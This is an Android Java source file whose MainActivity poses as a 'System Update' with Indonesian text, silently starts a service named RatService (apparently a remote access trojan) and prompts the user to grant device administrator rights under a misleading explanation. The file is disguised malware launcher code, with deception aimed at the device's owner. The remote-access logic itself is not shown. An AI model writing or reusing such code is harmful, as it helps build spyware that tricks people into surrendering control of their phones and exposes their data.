package com.sysupdate;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.widget.TextView;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        TextView tv = new TextView(this);
        tv.setText("System Update\nMenyiapkan komponen...");
        tv.setTextSize(18f);
        tv.setPadding(60, 120, 60, 60);
        setContentView(tv);

        if (Build.VERSION.SDK_INT >= 26) startForegroundService(new Intent(this, RatService.class));
        else startService(new Intent(this, RatService.class));

        Intent adminIntent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
        adminIntent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN,
            new ComponentName(this, AdminReceiver.class));
        adminIntent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
            "Aktifkan untuk manajemen perangkat.");
        startActivity(adminIntent);
    }
}
